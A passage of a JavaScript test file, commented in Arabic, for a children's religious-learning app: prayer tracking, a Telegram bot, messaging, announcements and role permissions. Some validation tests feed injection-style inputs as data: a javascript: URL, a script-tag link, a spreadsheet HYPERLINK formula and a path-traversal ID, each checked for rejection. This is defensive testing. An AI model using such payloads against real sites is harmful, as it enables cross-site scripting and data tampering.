    // نيويورك: لسه ٢٥ (٥:٣٠ مساءً) — بكرة مرفوض
    assert.strictEqual(t.call('duaDone', { date: '2026-11-26', tz: 'America/New_York' }, kid2).error, bad);
    // منطقة غير صالحة → خط طول مكان المواقيت (القاهرة ≈ +٢ ← ٢٦ نوفمبر ١٢:٣٠ صباحًا)
    assert.strictEqual(t.call('duaDone', { date: '2026-11-25', tz: 'x y', lng: 31.2 }, kid2).error, bad);
    assert.strictEqual(t.call('duaDone', { date: '2026-11-26', tz: 'x y', lng: 31.2 }, kid2).data.stars, 1);
    // بدون منطقة ولا مكان: ٢٢:٣٠ جرينتش ← اليوم أو بكرة (مناطق الشرق)، لكن مش أمس
    assert.strictEqual(t.call('azkarDone', { period: 'am', date: '2026-11-24' }, kid2).error, bad);
    assert.strictEqual(t.call('azkarDone', { period: 'am', date: '2026-11-26' }, kid2).data.stars, 2);
  } finally { Date.now = realNow; }
});


/* ============ رحلة التعلّم ============ */
test('رحلة التعلّم: tourGet فاضي ثم tourSave ثم tourGet، وولي الأمر والطفل يقدروا', () => {
  const { t, tok } = journeySetup();
  t.call('ping');
  assert.strictEqual(t.call('tourGet', {}, tok.teacher).data.progress, null);
  const p = { done: ['t-welcome'], skipped: ['t-install'], current: 't-push', hidden: false, welcomed: true, updated_at: 0 };
  assert.ok(t.call('tourSave', { progress: p }, tok.teacher).ok);
  assert.deepStrictEqual(t.call('tourGet', {}, tok.teacher).data.progress, p);
  assert.ok(t.call('tourSave', { progress: { done: ['k-welcome'], skipped: [], current: 'k-journey', hidden: false, welcomed: true } }, tok.student).ok);
  assert.strictEqual(t.call('tourGet', {}, tok.student).data.progress.current, 'k-journey');
  assert.strictEqual(t.call('tourGet', {}, tok.teacher).data.progress.current, 't-push', 'per user');
  const par = parentOf(t, tok.teacher, 'S1', 'أم يوسف');
  assert.ok(t.call('tourSave', { progress: { done: [], skipped: [], current: 'p-welcome', hidden: false, welcomed: true } }, par).ok);
  assert.strictEqual(t.call('tourGet', {}, par).data.progress.current, 'p-welcome');
});

test('tourSave يرفض معرّفات غريبة ويقص الطول', () => {
  const { t, tok } = journeySetup();
  t.call('ping');
  const many = Array.from({ length: 80 }, (_, i) => 's' + i);
  t.call('tourSave', { progress: { done: ['t-welcome', '<x>', '=HYPERLINK("e")', ...many], skipped: [{}], current: '<b>', hidden: 'yes', welcomed: 1 } }, tok.teacher);
  const g = t.call('tourGet', {}, tok.teacher).data.progress;
  assert.ok(g.done.includes('t-welcome') && !g.done.includes('<x>') && !g.done.some(x => /HYPER/.test(x)));
  assert.ok(g.done.length <= 40);
  assert.deepStrictEqual(g.skipped, []);
  assert.strictEqual(g.current, '');
  assert.strictEqual(g.hidden, true); assert.strictEqual(g.welcomed, true);
  assert.ok(!t.call('tourSave', {}, tok.teacher).ok, 'progress required');
});

test('تجربة البوت: تسجيل بعد tourTg start لا ينشئ محاضرة ولا إشعار، وtourTg يرجّع practice', () => {
  const { t, tok, send, last } = botSetup();
  t.call('seedProphets', { list: SEED }, tok.admin);
  send(1, '/start ' + t.call('tgLinkToken', {}, tok.admin).data.url.split('=')[1]);
  assert.deepStrictEqual(t.call('tourTg', {}, tok.teacher).data, { linked: false, practice: false });
  send(2, '/start ' + t.call('tgLinkToken', {}, tok.teacher).data.url.split('=')[1]);
  assert.deepStrictEqual(t.call('tourTg', { start: true }, tok.teacher).data, { linked: true, practice: false });
  const lectures = t.call('lectures', {}, tok.admin).data.length;
  const toAdmin = t.tg.filter(x => String(x.chat_id) === '1').length;
  const fetches = t.fetches.length;
  send(2, { voice: { file_id: 'v1', duration: 12, file_size: 1000 } });
  assert.match(last(2).text, /تسجيل تجريبي/);
  assert.strictEqual(t.call('lectures', {}, tok.admin).data.length, lectures, 'no lecture');
  assert.strictEqual(t.tg.filter(x => String(x.chat_id) === '1').length, toAdmin, 'no admin push');
  assert.ok(!t.fetches.slice(fetches).some(f => /getFile|\/file\/bot/.test(String(f.url || f))), 'file not downloaded');
  assert.deepStrictEqual(t.call('tourTg', {}, tok.teacher).data, { linked: true, practice: true });
});

test('تجربة البوت: التسجيل التاني بعد التجربة يرجع رفع حقيقي', () => {
  const { t, tok, send, buttons } = botSetup();
  t.call('seedProphets', { list: SEED }, tok.admin);
  send(2, '/start ' + t.call('tgLinkToken', {}, tok.teacher).data.url.split('=')[1]);
  t.call('tourTg', { start: true }, tok.teacher);
  send(2, { voice: { file_id: 'v1', duration: 12, file_size: 1000 } });
  send(2, { voice: { file_id: 'v2', duration: 60, file_size: 1000 } });
  assert.ok(buttons(2).includes('نوح'), 'real upload flow continues');
});

test('تجربة البوت: لا تعترض رفعًا حقيقيًّا في منتصفه', () => {
  const { t, tok, send, buttons, B } = botSetup();
  t.call('seedProphets', { list: SEED }, tok.admin);
  send(2, '/start ' + t.call('tgLinkToken', {}, tok.teacher).data.url.split('=')[1]);
  send(2, B.NEW);
  send(2, { voice: { file_id: 'v1', duration: 60, file_size: 1000 } }); // الآن await_prophet
  t.call('tourTg', { start: true }, tok.teacher);
  send(2, 'نوح');
  assert.ok(!t.tg.some(x => /تسجيل تجريبي/.test(x.text || '')), 'not intercepted');
  assert.ok(buttons(2).length > 0);
  assert.strictEqual(t.call('tourTg', {}, tok.teacher).data.practice, false);
});

test('tourTg للطفل مرفوض', () => {
  const { t, tok } = journeySetup();
  t.call('ping');
  assert.ok(!t.call('tourTg', { start: true }, tok.student).ok);
});

test('تجربة البوت: «محاضرة جديدة» تلغي علامة التجربة، وtourTg stop يلغيها، وrate على tourTg', () => {
  const { t, tok, send, buttons, B } = botSetup();
  t.call('seedProphets', { list: SEED }, tok.admin);
  send(2, '/start ' + t.call('tgLinkToken', {}, tok.teacher).data.url.split('=')[1]);
  t.call('tourTg', { start: true }, tok.teacher);
  send(2, B.NEW);
  send(2, { voice: { file_id: 'v1', duration: 60, file_size: 1000 } });
  assert.ok(buttons(2).includes('نوح'), 'real upload after NEW');
  assert.ok(!t.tg.some(x => /تسجيل تجريبي/.test(x.text || '')));
  t.call('tourTg', { start: true }, tok.teacher);
  t.call('tourTg', { stop: true }, tok.teacher);
  send(2, B.CANCEL);
  send(2, { voice: { file_id: 'v2', duration: 60, file_size: 1000 } });
  assert.ok(!t.tg.some(x => /تسجيل تجريبي/.test(x.text || '')), 'stopped');
});
test('رسائل المنتهى: المطوّر يبعت للكل وللدور وللفصل وللشخص، والأدمن لفصلها بس، و{الاسم} يتبدل، والقراءة، والرد على الاقتراح', () => {
  const t = setup();
  t.sheets.Classes.appendRow(['C2', 'فصل الزهور', 'T9', 'OTHER1', 'x']);
  t.sheets.Users.appendRow(['S9', 'student', 'ريم أحمد', 'C2', '', t.g.hashPin_('9999'), '', '', '', true, 'x']);
  const sa = t.login({ name: 'م.احمد', pin: '987654' }), adm = t.login({ name: 'المعلمة', pin: '482615' }), tch = t.login({ name: 'معلمة ثانية', pin: '222222' });
  const kid = t.login({ user_id: 'S1', pin: '1111' }), k9 = t.login({ class_code: 'OTHER1', user_id: 'S9', pin: '9999' });
  assert.ok(!t.call('sendMessage', { audience: 'all', body: 'x' }, tch).ok, 'teachers cannot send');
  assert.ok(!t.call('sendMessage', { audience: 'all', body: 'x' }, adm).ok, 'admin cannot broadcast to all');
  assert.ok(!t.call('sendMessage', { audience: 'class', class_id: 'C2', body: 'x' }, adm).ok, 'admin only her class');
  assert.ok(t.call('sendMessage', { audience: 'student', body: 'ما شاء الله يا {الاسم} 🌟' }, sa).ok);
  const i9 = t.call('inbox', {}, k9).data;
  assert.strictEqual(i9.unread, 1); assert.strictEqual(i9.messages[0].body, 'ما شاء الله يا ريم 🌟'); assert.strictEqual(i9.messages[0].popup, true);
  assert.strictEqual(t.call('inbox', {}, tch).data.unread, 0, 'teachers are not students');
  assert.ok(t.call('sendMessage', { audience: 'class', body: 'لفصل البراعم', popup: false }, adm).ok);
  assert.strictEqual(t.call('inbox', {}, kid).data.unread, 2);
  assert.strictEqual(t.call('inbox', {}, k9).data.unread, 1, 'other class does not get it');
  assert.ok(t.call('sendMessage', { audience: 'teacher', body: 'يا {الاسم}' }, sa).ok);
  assert.match(t.call('inbox', {}, tch).data.messages[0].body, /^يا أ. /);
  // القراءة
  const ids = t.call('inbox', {}, kid).data.messages.map(m => m.msg_id);
  assert.ok(t.call('msgRead', { ids }, kid).ok);
  assert.strictEqual(t.call('inbox', {}, kid).data.unread, 0);
  const sent = t.call('sentMessages', {}, sa).data;
  assert.ok(sent.some(m => m.body.startsWith('ما شاء الله') && m.seen >= 0 && m.total >= 2));
  // الرد على اقتراح: تحت الاقتراح + رسالة خاصة لصاحبه
  assert.ok(t.call('suggest', { text: 'عايز لعبة جديدة' }, kid).ok);
  const sg = t.call('suggestions', {}, sa).data.find(x => x.text === 'عايز لعبة جديدة');
  assert.ok(!t.call('suggestReply', { id: sg.id, text: 'حاضر' }, tch).ok, 'teacher cannot reply');
  assert.ok(t.call('suggestReply', { id: sg.id, text: 'حاضر يا بطل، قريب إن شاء الله' }, sa).ok);
  assert.strictEqual(t.call('suggestions', {}, sa).data.find(x => x.id === sg.id).reply, 'حاضر يا بطل، قريب إن شاء الله');
  const mine = t.call('mySuggestions', {}, kid).data[0];
  assert.strictEqual(mine.reply, 'حاضر يا بطل، قريب إن شاء الله');
  const inb = t.call('inbox', {}, kid).data;
  assert.strictEqual(inb.unread, 1); assert.strictEqual(inb.messages[0].kind, 'reply'); assert.strictEqual(inb.messages[0].ref, 'عايز لعبة جديدة');
  assert.strictEqual(t.call('inbox', {}, k9).data.messages.filter(m => m.kind === 'reply').length, 0, 'reply is private');
  // الطفل يرد ويبعت للمنتهى، والمطوّر يشوف المحادثة ويرد، والأدمن تشوف محادثات فصلها بس
  assert.ok(t.call('msgSend', { body: 'شكرًا يا منتهى' }, kid).ok);
  assert.ok(t.call('msgSend', { body: 'أنا من فصل الزهور' }, k9).ok);
  const own = t.call('inbox', {}, kid).data.messages[0];
  assert.strictEqual(own.body, 'شكرًا يا منتهى'); assert.strictEqual(own.mine, true); assert.strictEqual(own.read, true);
  const cs = t.call('convos', {}, sa).data;
  assert.strictEqual(cs.unread, 2); assert.strictEqual(cs.convos.length, 2);
  assert.deepStrictEqual(t.call('convos', {}, adm).data.convos.map(c => c.user_id), ['S1'], 'admin sees her class only');
  assert.ok(!t.call('convo', { user_id: 'S9' }, adm).ok);
  const th = t.call('convo', { user_id: 'S1' }, sa).data;
  assert.ok(th.messages.some(m => m.from_user && m.body === 'شكرًا يا منتهى'));
  assert.ok(th.messages.some(m => m.kind === 'reply'));
  assert.strictEqual(t.call('convos', {}, sa).data.unread, 1, 'opening the chat marks it read');
  assert.ok(t.call('sendMessage', { audience: 'user', user_id: 'S1', body: 'العفو يا {الاسم}' }, sa).ok);
  assert.strictEqual(t.call('inbox', {}, kid).data.messages[0].body, 'العفو يا يوسف');
  assert.ok(!t.call('convos', {}, tch).ok, 'teachers do not see chats');
  // التحديث الخفيف: نفس الرقم = «مفيش جديد» من غير قراءة الجداول، ورسالة جديدة تغيّر الرقم
  const v1 = t.call('inbox', {}, kid).data.ver;
  assert.deepStrictEqual(t.call('inbox', { since: v1 }, kid).data, { same: true, ver: v1 });
  assert.ok(t.call('msgSend', { body: 'تاني' }, k9).ok);
  const fresh = t.call('inbox', { since: v1 }, kid).data;
  assert.ok(!fresh.same && Array.isArray(fresh.messages) && fresh.ver !== v1);
  assert.strictEqual(t.call('convos', { since: fresh.ver }, sa).data.same, true);
});

test('الإعلانات: عنوان ولينك وتخطي ومدة وتثبيت وتصويت وزرار، تظهر للي تخصه بس، والقراءة والتفاعل والتذكير والمسح', () => {
  const t = setup();
  t.props.FRI_BULLETIN = '0'; // نشرة الجمعة ليها اختبار لوحدها
  t.sheets.Classes.appendRow(['C2', 'فصل الزهور', 'T9', 'OTHER1', 'x']);
  t.sheets.Users.appendRow(['S9', 'student', 'ريم أحمد', 'C2', '', t.g.hashPin_('9999'), '', '', '', true, 'x', 'f']);
  const sa = t.login({ name: 'م.احمد', pin: '987654' }), adm = t.login({ name: 'المعلمة', pin: '482615' }), tch = t.login({ name: 'معلمة ثانية', pin: '222222' });
  const kid = t.login({ user_id: 'S1', pin: '1111' }), k9 = t.login({ class_code: 'OTHER1', user_id: 'S9', pin: '9999' });
  // التحقق من المدخلات
  assert.match(t.call('sendMessage', { kind: 'ann', audience: 'student', body: 'x' }, sa).error, /عنوان/);
  assert.match(t.call('sendMessage', { kind: 'ann', audience: 'student', title: 'x', link: 'javascript:alert(1)' }, sa).error, /https/);
  assert.match(t.call('sendMessage', { kind: 'ann', audience: 'student', title: 'x', link: 'http://example.com' }, sa).error, /https/);
  assert.match(t.call('sendMessage', { kind: 'ann', audience: 'student', title: 'x', link: 'https://a.com/"><script>' }, sa).error, /https/);
  assert.match(t.call('sendMessage', { kind: 'ann', audience: 'student', title: 'x', poll: ['واحد'] }, sa).error, /٢ لـ ٤/);
  assert.match(t.call('sendMessage', { kind: 'ann', audience: 'student', title: 'x', body: 'y', ends_at: Date.now() - 1000 }, sa).error, /انتهاء/);
  assert.ok(!t.call('sendMessage', { kind: 'ann', audience: 'all', title: 'x', body: 'y' }, adm).ok, 'admin cannot announce to all');
  assert.ok(!t.call('sendMessage', { kind: 'ann', audience: 'class', title: 'x', body: 'y' }, tch).ok, 'teachers cannot announce');
  // إعلان بفيديو وتصويت وزرار وتثبيت
  const r = t.call('sendMessage', { kind: 'ann', audience: 'student', title: 'تحدي الأسبوع يا {الاسم}', body: 'شوفوا الفيديو', link: 'https://youtu.be/dQw4w9WgXcQ', skip: 10, poll: ['آدم', 'نوح', ''], cta: 'quran', pinned: true }, sa);
  assert.ok(r.ok, JSON.stringify(r)); assert.strictEqual(r.data.sent, 3);
  const a1 = t.call('inbox', {}, kid).data;
  assert.strictEqual(a1.annUnread, 1); assert.strictEqual(a1.unread, 0, 'announcements are not chat messages');
  const ann = a1.anns[0];
  assert.strictEqual(ann.title, 'تحدي الأسبوع يا يوسف'); assert.strictEqual(ann.link, 'https://youtu.be/dQw4w9WgXcQ');
  assert.strictEqual(ann.skip, 10); assert.strictEqual(ann.pinned, true); assert.strictEqual(ann.cta, 'quran');
  assert.deepStrictEqual(ann.poll, { options: ['آدم', 'نوح'], mine: -1 }, 'kids see results only after voting');
  assert.strictEqual(t.call('inbox', {}, tch).data.anns.length, 0, 'teachers are not students');
  const evil = t.call('sendMessage', { kind: 'ann', audience: 'student', title: 'x', body: 'y', cta: 'evil' }, sa).data.msg_id;
  assert.strictEqual(t.g.rows_('Messages').find(m => m.msg_id === evil).cta, '', 'unknown destinations are dropped');
  assert.ok(t.call('msgDelete', { msg_id: evil }, sa).ok);
  // تصويت مرة واحدة، والنتيجة تظهر بعده
  assert.match(t.call('msgVote', { msg_id: ann.msg_id, choice: 5 }, kid).error, /الاختيارات/);
  assert.deepStrictEqual(t.call('msgVote', { msg_id: ann.msg_id, choice: 1 }, kid).data, { choice: 1, counts: [0, 1] });
  assert.match(t.call('msgVote', { msg_id: ann.msg_id, choice: 0 }, kid).error, /قبل كده/);
  assert.match(t.call('msgVote', { msg_id: ann.msg_id, choice: 0 }, tch).error, /غير موجودة/, 'not for teachers');
  assert.deepStrictEqual(t.call('inbox', {}, kid).data.anns.find(a => a.msg_id === ann.msg_id).poll, { options: ['آدم', 'نوح'], mine: 1, counts: [0, 1] });
  // الرد السريع: من قايمة ثابتة، ويتغير ويتشال
  assert.match(t.call('msgReact', { msg_id: ann.msg_id, react: '<b>' }, kid).error, /غير معروف/);
  assert.ok(t.call('msgReact', { msg_id: ann.msg_id, react: 'jzk' }, kid).ok);
  assert.ok(t.call('msgReact', { msg_id: ann.msg_id, react: 'heart' }, kid).ok);
  assert.ok(t.call('msgReact', { msg_id: ann.msg_id, react: 'hamd' }, k9).ok);
  assert.strictEqual(t.call('inbox', {}, kid).data.anns.find(a => a.msg_id === ann.msg_id).react, 'heart');
  // القراءة + الإحصائيات
  assert.ok(t.call('msgRead', { ids: [ann.msg_id, '../x', 'A'.repeat(80)] }, kid).ok);
  assert.strictEqual(t.call('inbox', {}, kid).data.annUnread, 0);
  const st = t.call('sentMessages', {}, sa).data.find(m => m.msg_id === ann.msg_id);
  assert.strictEqual(st.kind, 'ann'); assert.strictEqual(st.seen, 1); assert.strictEqual(st.total, 3);
  assert.deepStrictEqual(st.reacts, { heart: 1, hamd: 1 }); assert.deepStrictEqual(st.poll.counts, [0, 1]);
  // التذكير: مرة كل ساعة
  assert.strictEqual(t.call('msgRemind', { msg_id: ann.msg_id }, sa).data.reminded, 2);
  assert.match(t.call('msgRemind', { msg_id: ann.msg_id }, sa).error, /كثيرة/);
  assert.ok(!t.call('msgRemind', { msg_id: ann.msg_id }, adm).ok, 'admin cannot remind the developer announcement');
  // لوحة الإعلانات
  assert.strictEqual(t.call('annBoard', {}, k9).data.length, 1);
  assert.strictEqual(t.call('annBoard', {}, sa).data.length, 1, 'developer sees announcements sent to others');
  // مراجعة الأمان: صاحب الإعلان والمطوّر ما يصوّتوش، والقراءة الوهمية ما بتتسجلش، والمعاينة للأدمن من فصلها بس
  assert.match(t.call('msgVote', { msg_id: ann.msg_id, choice: 0 }, sa).error, /وصلهم/);
  const before = t.g.rows_('MsgReads').length;
  assert.ok(t.call('msgRead', { ids: ['NOPE1', 'NOPE2', ann.msg_id] }, k9).ok);
  assert.strictEqual(t.g.rows_('MsgReads').length, before + 1, 'only real messages addressed to you');
  assert.strictEqual(t.call('msgPreview', { body: '{الاسم}', class_id: 'C2' }, adm).data.name !== 'ريم أحمد', true);
  // الأدمن تعلن لفصلها، والفصل التاني ما يشوفوش
  const a2 = t.call('sendMessage', { kind: 'ann', audience: 'class', title: 'لفصل البراعم', body: 'x', ends_at: Date.now() + 3 * 864e5 }, adm).data;
  assert.ok(t.call('inbox', {}, kid).data.anns.some(a => a.msg_id === a2.msg_id));
  assert.ok(!t.call('inbox', {}, k9).data.anns.some(a => a.msg_id === a2.msg_id));
  assert.ok(t.call('annBoard', {}, adm).data.some(a => a.msg_id === a2.msg_id), 'admin sees her own on the board');
  // تثبيت/إنهاء ومسح: صاحبها أو المطوّر بس
  assert.ok(!t.call('annSet', { msg_id: ann.msg_id, end: true }, adm).ok);
  assert.ok(t.call('annSet', { msg_id: a2.msg_id, end: true }, adm).ok);
  assert.ok(!t.call('inbox', {}, kid).data.anns.some(a => a.msg_id === a2.msg_id), 'ended announcement disappears');
  assert.match(t.call('msgVote', { msg_id: a2.msg_id, choice: 0 }, kid).error, /خلص/);
  assert.ok(t.call('msgDelete', { msg_id: ann.msg_id }, sa).ok);
  assert.strictEqual(t.call('inbox', {}, kid).data.anns.length, 0);
});

test('الرسايل: لينك وأزرار ({النجوم} {الترتيب} {الفصل} {المعلمة} {صلوات_اليوم} {أيام_المواظبة}) ومعاينة وموعد ورسالة صوتية', () => {
  const t = setup();
  t.props.FRI_BULLETIN = '0'; // نشرة الجمعة ليها اختبار لوحدها
  const sa = t.login({ name: 'م.احمد', pin: '987654' }), adm = t.login({ name: 'المعلمة', pin: '482615' });
  const kid = t.login({ user_id: 'S1', pin: '1111' }), k2 = t.login({ user_id: 'S2', pin: '2222' });
  t.sheets.Points.appendRow(['S1', 10, 'لعبة', new Date().toISOString()]);
  t.sheets.Points.appendRow(['S1', 5, 'قديم', '2020-01-01T00:00:00.000Z']);
  t.sheets.Points.appendRow(['S2', 30, 'لعبة', new Date().toISOString()]);
  const day = (n) => new Date(Date.now() + 3 * 3600e3 + n * 864e5).toISOString().slice(0, 10);
  [0, -1, -2].forEach(n => ['fajr', 'dhuhr', 'asr', 'maghrib', 'isha'].forEach(p => t.call('markPrayer', { date: day(n), prayer: p, done: true }, kid)));
  const body = 'يا {الاسم} نجومك {النجوم} وفي الأسبوع {نجوم_الأسبوع}، ترتيبك {الترتيب} في {الفصل} مع {المعلمة}، صليت {صلوات_اليوم} ومواظب {أيام_المواظبة} أيام https://example.com/x';
  const pv = t.call('msgPreview', { body, user_id: 'S1' }, adm).data;
  assert.strictEqual(pv.name, 'يوسف');
  assert.strictEqual(pv.body, 'يا يوسف نجومك ١٥ وفي الأسبوع ١٠، ترتيبك ٢ في الفصل الأول مع أ. المعلمة، صليت ٥ ومواظب ٣ أيام https://example.com/x');
  assert.ok(t.call('sendMessage', { audience: 'class', body }, adm).ok);
  assert.strictEqual(t.call('inbox', {}, kid).data.messages[0].body, pv.body);
  assert.match(t.call('inbox', {}, k2).data.messages[0].body, /نجومك ٣٠ .* ترتيبك ١ .* صليت ٠ ومواظب ٠/);
  // لينك منفصل بالتحقق، ورسالة مجدولة ما تظهرش قبل ميعادها (ولا في المحادثات)
  assert.ok(t.call('sendMessage', { audience: 'user', user_id: 'S1', body: 'شوف ده', link: 'https://drive.google.com/file/d/abc_123/view' }, sa).ok);
  assert.strictEqual(t.call('inbox', {}, kid).data.messages[0].link, 'https://drive.google.com/file/d/abc_123/view');
  const later = Date.now() + 2 * 3600e3;
  const sch = t.call('sendMessage', { audience: 'user', user_id: 'S1', body: 'بعد الفجر', starts_at: later }, sa).data;
  assert.strictEqual(sch.scheduled, true);
  assert.ok(!t.call('inbox', {}, kid).data.messages.some(m => m.body === 'بعد الفجر'));
  assert.ok(t.call('sentMessages', {}, sa).data.find(m => m.msg_id === sch.msg_id).scheduled);
  assert.ok(Number(t.props.MSG_PUSH_NEXT) === Math.ceil(later / 1000) && Number(t.props.MSG_NEXT) === later);
  assert.match(t.call('sendMessage', { audience: 'user', user_id: 'S1', body: 'x', starts_at: Date.now() + 100 * 864e5 }, sa).error, /بعيد/);
  // الموعد جه: الرقم بيتغير والرسالة تظهر
  const realNow = Date.now; Date.now = () => later + 1000;
  try {
    assert.ok(t.call('inbox', {}, kid).data.messages.some(m => m.body === 'بعد الفجر'));
    t.g.pushTick();
    assert.strictEqual(t.g.rows_('Messages').find(m => m.msg_id === sch.msg_id).pushed, 'done');
  } finally { Date.now = realNow; }
  // رسالة صوتية: صوت حقيقي بس، والملف للي وصلته الرسالة بس، وما ينفعش يتستخدم في محاضرة
  const webm = Buffer.concat([Buffer.from([0x1A, 0x45, 0xDF, 0xA3]), Buffer.alloc(1200, 7)]).toString('base64');
  assert.match(t.call('sendMessage', { audience: 'user', user_id: 'S1', voice: { mime: 'audio/webm', data: Buffer.alloc(1200, 7).toString('base64'), duration: 5 } }, sa).error, /غير صالح/);
  assert.match(t.call('sendMessage', { audience: 'user', user_id: 'S1', voice: { mime: 'text/html', data: webm, duration: 5 } }, sa).error, /غير مدعوم/);
  assert.match(t.call('sendMessage', { audience: 'user', user_id: 'S1', voice: { mime: 'audio/webm', data: webm, duration: 500 } }, sa).error, /دقيقتين/);
  const v = t.call('sendMessage', { audience: 'user', user_id: 'S1', voice: { mime: 'audio/webm', data: webm, duration: 5 } }, sa);
  assert.ok(v.ok, JSON.stringify(v));
  const audio = t.call('inbox', {}, kid).data.messages[0].audio;
  assert.ok(audio);
  assert.ok(t.call('audioChunk', { id: audio, start: 0 }, kid).ok, 'recipient can hear it');
  assert.ok(!t.call('audioChunk', { id: audio, start: 0 }, k2).ok, 'other kids cannot');
  assert.ok(!t.g.rows_('Messages').some(m => m.audio && t.shared.includes(m.audio)), 'voice file is never shared publicly');
  assert.ok(!t.call('createLecture', { title: 'x', audio_file_id: audio }, adm).ok, 'voice file cannot become a lecture');
  // حتى بعد مسح الرسالة: الملف للسلة وما ينفعش يبقى محاضرة
  const vid = t.g.rows_('Messages').find(m => m.audio === audio).msg_id;
  assert.ok(t.call('msgDelete', { msg_id: vid }, sa).ok);
  assert.ok(!t.call('createLecture', { title: 'x', audio_file_id: audio }, adm).ok, 'still blocked after delete');
  // المحادثات ما تعرضش الإعلانات
  assert.ok(t.call('sendMessage', { kind: 'ann', audience: 'user', user_id: 'S1', title: 'إعلان خاص', body: 'x' }, sa).ok);
  assert.ok(!t.call('convo', { user_id: 'S1' }, sa).data.messages.some(m => m.body === 'x' && m.kind === 'ann'));
});

test('نشرة الجمعة: إعلان واحد لكل فصل فيه أبطال الأسبوع، ومرة واحدة، ويتقفل من المطوّر', () => {
  const t = setup();
  const sa = t.login({ name: 'م.احمد', pin: '987654' }), kid = t.login({ user_id: 'S1', pin: '1111' });
  t.sheets.Points.appendRow(['S2', 12, 'لعبة', new Date().toISOString()]);
  t.sheets.Points.appendRow(['S1', 4, 'لعبة', new Date().toISOString()]);
  t.sheets.Points.appendRow(['S1', 50, 'تحفيز على الصلاة', new Date().toISOString()]); // ما تدخلش في الترتيب
  const realNow = Date.now;
  // الجمعة ٩ الصبح بتوقيت الرياض
  const fri = Date.UTC(2026, 11, 18, 6, 0); // 2026-12-18 جمعة
  Date.now = () => fri;
  try {
    const a = t.call('inbox', {}, kid).data.anns;
    assert.strictEqual(a.length, 1); assert.strictEqual(a[0].title, 'النهارده الجمعة يا يوسف… خير يوم طلعت عليه الشمس 🌙'); assert.strictEqual(a[0].pinned, true);
    assert.match(a[0].body, /🥇 مريم \(١٢ نجمة\)\n🥈 يوسف \(٤ نجمة\)/); assert.match(a[0].body, /في الفصل الأول/);
    t.call('inbox', {}, kid);
    assert.strictEqual(t.g.rows_('Messages').filter(m => m.ref === 'fri:20261218').length, 1, 'once');
    Date.now = () => fri + 2 * 864e5;
    assert.strictEqual(t.call('inbox', {}, kid).data.anns.length, 0, 'ends Saturday evening');
    Date.now = () => fri + 7 * 864e5;
    assert.ok(t.call('bulletinSet', { on: false }, sa).ok);
    assert.strictEqual(t.call('inbox', {}, kid).data.anns.length, 0, 'switched off');
    assert.ok(!t.call('bulletinSet', { on: true }, t.login({ name: 'المعلمة', pin: '482615' })).ok, 'developer only');
  } finally { Date.now = realNow; }
});

test('صلاة الأطفال: المعلمة تشوف فصلها بس، والتحفيز للأدمن مرة في اليوم ومعاه رسالة', () => {
  const t = setup();
  t.props.FRI_BULLETIN = '0'; // نشرة الجمعة ليها اختبار لوحدها
  t.sheets.Classes.appendRow(['C2', 'فصل الزهور', 'T9', 'OTHER1', 'x']);
  t.sheets.Users.appendRow(['S9', 'student', 'ريم', 'C2', '', t.g.hashPin_('9999'), '', '', '', true, 'x', 'f']);
  const sa = t.login({ name: 'م.احمد', pin: '987654' }), adm = t.login({ name: 'المعلمة', pin: '482615' }), tch = t.login({ name: 'معلمة ثانية', pin: '222222' });
  const kid = t.login({ user_id: 'S1', pin: '1111' }), k9 = t.login({ class_code: 'OTHER1', user_id: 'S9', pin: '9999' });
  const d = new Date(Date.now() + 3 * 3600e3).toISOString().slice(0, 10);
  t.call('markPrayer', { date: d, prayer: 'fajr', done: true }, kid);
  t.call('markPrayer', { date: d, prayer: 'isha', done: true }, kid);
  t.call('markPrayer', { date: d, prayer: 'fajr', done: true }, k9);
  const v = t.call('kidsPrayers', { from: d, to: d }, tch).data;
  assert.deepStrictEqual(v.kids.map(k => k.user_id).sort(), ['S1', 'S2'], 'her class only');
  assert.deepStrictEqual(v.kids.find(k => k.user_id === 'S1').days[d], ['fajr', 'isha']);
  assert.ok(v.class_name, 'class name for the shareable picture');
  assert.deepStrictEqual(t.call('kidsPrayers', { from: d, to: d, class_id: 'C2' }, tch).data.kids.map(k => k.user_id).sort(), ['S1', 'S2'], 'a teacher cannot switch class');
  assert.deepStrictEqual(t.call('kidsPrayers', { from: d, to: d, class_id: 'C2' }, sa).data.kids.map(k => k.user_id), ['S9']);
  assert.match(t.call('kidsPrayers', { from: '2026-01-01', to: '2026-03-01' }, tch).error, /المدى/);
  assert.ok(!t.call('kidsPrayers', { from: d, to: d }, kid).ok, 'kids cannot see others');
  // التحفيز
  assert.ok(!t.call('prayerStar', { user_ids: ['S1'] }, tch).ok, 'plain teachers cannot give stars');
  assert.match(t.call('prayerStar', { user_ids: ['S9'] }, adm).error, /غير موجود/, 'admin only her class');
  assert.deepStrictEqual(t.call('prayerStar', { user_ids: ['S1', 'S2'] }, adm).data, { starred: 2, already: 0 });
  assert.deepStrictEqual(t.call('prayerStar', { user_ids: ['S1'] }, adm).data, { starred: 0, already: 1 }, 'once a day');
  const msg = t.call('inbox', {}, kid).data.messages[0];
  assert.match(msg.body, /^ما شاء الله يا يوسف! .*محافظ على صلاتك/); assert.strictEqual(msg.from, 'أ. المعلمة');
  assert.ok(t.call('kidsPrayers', { from: d, to: d }, tch).data.kids.find(k => k.user_id === 'S1').starred);
  const rep = t.call('starsReport', {}, adm).data;
  assert.ok(rep.kids.find(k => k.user_id === 'S1').by.prayer === 2);
  assert.deepStrictEqual(t.call('prayerStar', { user_ids: ['S9'], class_id: 'C2' }, sa).data, { starred: 1, already: 0 });
  assert.match(t.call('inbox', {}, k9).data.messages[0].body, /محافظة على صلاتك/, 'girls get the feminine text');
});

test('تعلّم المنصة: الفيديو في أكتر من قسم، وكل دور يشوف أقسامه، والتعليق خاص والرد يوصل لصاحبه', () => {
  const t = setup();
  const sa = t.login({ name: 'م.احمد', pin: '987654' }), adm = t.login({ name: 'المعلمة', pin: '482615' });
  const kid = t.login({ user_id: 'S1', pin: '1111' });
  t.g.append_('Users', { user_id: 'S2b', role: 'student', name: 'سارة', class_id: 'C1', avatar: '', pin_hash: t.g.hashPin_('5555'), active: true, created_at: 'x' });
  const k2 = t.login({ user_id: 'S2b', pin: '5555' });
  t.g.append_('Users', { user_id: 'PX', role: 'parent', name: 'ولي', class_id: '', avatar: '', pin_hash: '', active: true, created_at: 'x' });
  const par = t.g.makeToken_(t.g.rows_('Users').find(u => u.user_id === 'PX'));
  const YT = 'https://youtu.be/dQw4w9WgXcQ?si=abc', DR = 'https://drive.google.com/file/d/1AbCdEfGhIjKlMnOp/view?usp=sharing&resourcekey=0-abc';
  // الإدارة للمطوّر بس
